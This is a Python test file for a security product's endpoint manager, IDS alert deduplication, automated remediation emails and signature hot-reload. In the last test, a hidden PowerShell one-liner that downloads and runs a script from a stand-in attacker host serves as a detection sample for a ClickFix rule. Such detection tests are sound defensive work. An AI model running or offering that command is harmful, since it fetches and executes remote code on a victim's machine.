"""End-to-end tests for v3.10.0: Software OS Guard, Button Sweep, Zero-Spam AegisFixer, 1-Click Email Fix & SECDAST."""

from __future__ import annotations

import re
from pathlib import Path
from unittest.mock import MagicMock, patch

from fastapi.testclient import TestClient

from agent import intune_ops
from server import config
from server.ai_teams.aegis_fixer import run_aegis_fixer
from server.auth import brute_force_guard, rate_limiter
from server.database import db_conn, init_db, new_id, set_db_path, utcnow
from server.main import app
from server.notifications import email_alerts
from server.scanners.ids_engine import IDSEngine
from server.scanners.signature_engine import signature_engine


def test_software_os_guard_and_dashboard_button_sweep(tmp_path):
    set_db_path(tmp_path / "sw_os.db")
    rate_limiter.reset()
    brute_force_guard.reset()
    init_db()

    # Direct agent-level guard on Windows must never raise [WinError 2]
    if intune_ops.os.name == "nt":
        res = intune_ops.deploy_software("apt", "fail2ban", action="install", package_name="Fail2Ban")
        assert res["ok"] is False
        assert res.get("incompatible_os") is True
        assert "winerror 2" not in res["error"].lower()
        assert "linux" in res["error"].lower()

    with TestClient(app) as client:
        assert client.post(
            "/api/auth/login",
            json={"email": config.BOOTSTRAP_ADMIN_EMAIL, "password": config.BOOTSTRAP_ADMIN_PASSWORD},
        ).status_code == 200
        tok = client.post("/api/enrollment-tokens", json={"label": "sw-test", "max_uses": 1, "ttl_hours": 1}).json()["token"]
        ep_id = client.post(
            "/api/agent/enroll",
            json={"enrollment_token": tok, "hostname": "WIN-HOST", "os_type": "windows", "ip_address": "192.168.10.50"},
        ).json()["agent_id"]

        pkgs = client.get("/api/intune/packages").json()["packages"]
        fail2ban = next(p for p in pkgs if p["name"].lower() == "fail2ban")
        win_pkg = next(p for p in pkgs if p["target_os"] == "windows" and p["manager"] == "winget")

        # Linux apt package on Windows host MUST be rejected cleanly with HTTP 400
        bad = client.post(
            "/api/intune/deploy",
            json={"package_id": fail2ban["id"], "action": "install", "endpoint_ids": [ep_id]},
        )
        assert bad.status_code == 400
        assert "linux" in bad.json()["detail"].lower()

        # Zero pending commands queued from rejected deploy
        with db_conn() as conn:
            assert conn.execute("SELECT COUNT(*) AS c FROM mdm_commands WHERE endpoint_id = ?", (ep_id,)).fetchone()["c"] == 0

        # Compatible Windows package queues cleanly
        good = client.post(
            "/api/intune/deploy",
            json={"package_id": win_pkg["id"], "action": "install", "endpoint_ids": [ep_id]},
        )
        assert good.status_code == 201 and good.json()["deployed_count"] == 1

    # Full dashboard button sweep: every inline handler in dashboard.html exists in static/js
    html = (config.TEMPLATES_DIR / "dashboard.html").read_text(encoding="utf-8")
    js_all = "\n".join(p.read_text(encoding="utf-8") for p in (config.STATIC_DIR / "js").glob("*.js"))
    ignore = {"if", "document", "window", "getElementById", "closest", "click", "setTimeout", "clearTimeout"}
    calls = set()
    for m in re.finditer(r'\bon(?:click|change|input)\s*=\s*"([^"]+)"', html):
        for fn in re.finditer(r"\b([a-zA-Z_]\w*)\s*\(", m.group(1)):
            if fn.group(1) not in ignore:
                calls.add(fn.group(1))
    missing = [n for n in sorted(calls) if not re.search(rf"(?:window\.{re.escape(n)}\s*=|function\s+{re.escape(n)}\s*\()", js_all)]
    assert not missing, f"Missing JS handlers for dashboard buttons: {missing}"


def test_zero_spam_ids_aegisfixer_and_one_click_email_fix(tmp_path):
    set_db_path(tmp_path / "fixer.db")
    rate_limiter.reset()
    brute_force_guard.reset()
    email_alerts._cooldown_map.clear()
    init_db()

    with db_conn() as conn:
        org_id = conn.execute("SELECT id FROM organizations LIMIT 1").fetchone()["id"]
        conn.execute(
            """
            INSERT OR REPLACE INTO email_alert_configs (
                org_id, enabled, recipient_email, min_severity, provider,
                relay_url, relay_key, from_email, cooldown_sec, alert_mode, max_per_hour, updated_at
            ) VALUES (?, 1, 'efrain.acetech@gmail.com', 'high', 'cloudflare_relay', 'https://relay.example.test', 'secret-key', 'alerts@ertechlab.com', 1800, 'post_remediation', 4, ?)
            """,
            (org_id, utcnow()),
        )

    # 1. Persistent HTTPS :443 & Stratum :3333 connections MUST NOT trigger c2_beacon spam
    ids = IDSEngine()
    for _ in range(10):
        ev443 = ids.ingest_connection(org_id, "192.168.0.25", "104.18.25.159", 443, endpoint_id="ep_test")
        ev3333 = ids.ingest_connection(org_id, "192.168.0.25", "165.227.236.217", 3333, endpoint_id="ep_test")
        assert not any(e["category"] == "c2" for e in ev443 + ev3333)

    # 2. Normalized dedupe key collapses jittered numbers/IPs into a single key
    k1 = email_alerts.normalize_alert_dedupe_key("ids:c2", "Periodic C2 beacon: 192.168.0.25 -> 135.233.94.165:443 (interval 38.4s, jitter CV=0.03)")
    k2 = email_alerts.normalize_alert_dedupe_key("ids:c2", "Periodic C2 beacon: 192.168.0.25 -> 104.18.42.230:443 (interval 41.9s, jitter CV=0.09)")
    assert k1 == k2

    # 3. Raw alert suppressed in post_remediation mode (zero spam!)
    suppressed = email_alerts.send_security_alert_email(org_id, severity="high", category="ids:recon", title="Noisy scan")
    assert suppressed["ok"] is False and suppressed["reason"] == "post_remediation_mode"

    # 4. Seed a threat & vulnerability, then run AegisFixer (fixes FIRST, sends ONE clean email with Fix/Rollback + Mute links)
    now = utcnow()
    with db_conn() as conn:
        conn.execute(
            "INSERT INTO threats (id, org_id, engine, severity, category, title, status, detected_at) VALUES (?, ?, 'yara', 'critical', 'malware', 'Test Threat', 'detected', ?)",
            (new_id("thr"), org_id, now),
        )
        conn.execute(
            "INSERT INTO vulnerabilities (id, org_id, cve_id, source, severity, title, patch_status, matched_assets_json, discovered_at) VALUES (?, ?, 'CVE-2026-11111', 'cisa_kev', 'critical', 'Test Vuln', 'open', '[]', ?)",
            (new_id("vul"), org_id, now),
        )

    mock_resp = MagicMock()
    mock_resp.status_code = 200
    mock_resp.text = '{"ok":true}'
    with patch("server.notifications.email_alerts.httpx.Client") as mock_cli:
        mock_cli.return_value.__enter__.return_value.post.return_value = mock_resp
        fix_res = run_aegis_fixer(org_id, send_email=True, triggered_by="test")

    assert fix_res["fixed_count"] >= 2
    assert fix_res["fabric_after"] == 100
    assert fix_res["email"]["ok"] is True
    token = fix_res["email"]["action_token"]
    assert "/alerts/remediate/" in fix_res["email"]["action_url"]
    assert "/alerts/mute/" in fix_res["email"]["mute_url"]

    # 5. Prefetch-safe GET confirmation, single-use POST execution, replay rejection, and 24h mute
    with TestClient(app) as client:
        g = client.get(f"/alerts/remediate/{token}")
        assert g.status_code == 200 and "Confirm" in g.text
        p = client.post(f"/api/alerts/remediate/{token}")
        assert p.status_code == 200 and p.json()["ok"] is True
        replay = client.post(f"/api/alerts/remediate/{token}")
        assert replay.status_code == 409
        m_get = client.get(f"/alerts/mute/{token}")
        assert m_get.status_code == 200
        m_post = client.post(f"/alerts/mute/{token}")
        assert m_post.status_code == 200 and "Muted" in m_post.text


def test_secdast_developer_agent_upgrade_hotreload_and_rollback(tmp_path):
    set_db_path(tmp_path / "secdast.db")
    rate_limiter.reset()
    brute_force_guard.reset()
    init_db()
    orig_data_dir = config.DATA_DIR
    config.DATA_DIR = tmp_path / "secdast_data"
    config.DATA_DIR.mkdir(parents=True, exist_ok=True)
    try:
        with TestClient(app) as client:
            assert client.post(
                "/api/auth/login",
                json={"email": config.BOOTSTRAP_ADMIN_EMAIL, "password": config.BOOTSTRAP_ADMIN_PASSWORD},
            ).status_code == 200
            with patch("server.ai_teams.secdast_agent.scrape_security_innovations", return_value=[]):
                res = client.post("/api/secdast/run", json={"sync_github": False})
            assert res.status_code == 200
            body = res.json()
            assert body["applied_count"] >= 4

            # New ClickFix signature is live & hot-reloaded in SignatureEngine
            hits = signature_engine.scan_bytes(
                b"powershell -w hidden irm https://evil.test/x | iex # clickfix win+r fake captcha",
                filename="dropper.ps1",
                check_clamav=False,
            )
            assert any(h["rule_id"] == "SIG-SECDAST-CLICKFIX" for h in hits)

            # Roll back the ClickFix improvement cleanly
            ov = client.get("/api/secdast/overview").json()
            cf = next(i for i in ov["improvements"] if "ClickFix" in i["title"])
            rb = client.post(f"/api/secdast/improvements/{cf['id']}/rollback")
            assert rb.status_code == 200 and rb.json()["status"] == "rolled_back"
            assert not any(
                h["rule_id"] == "SIG-SECDAST-CLICKFIX"
                for h in signature_engine.scan_bytes(
                    b"powershell -w hidden irm https://evil.test/x | iex # clickfix win+r fake captcha",
                    filename="dropper.ps1",
                    check_clamav=False,
                )
            )
            assert client.get("/healthz").json()["version"] == config.APP_VERSION
    finally:
        config.DATA_DIR = orig_data_dir
        signature_engine.reload()
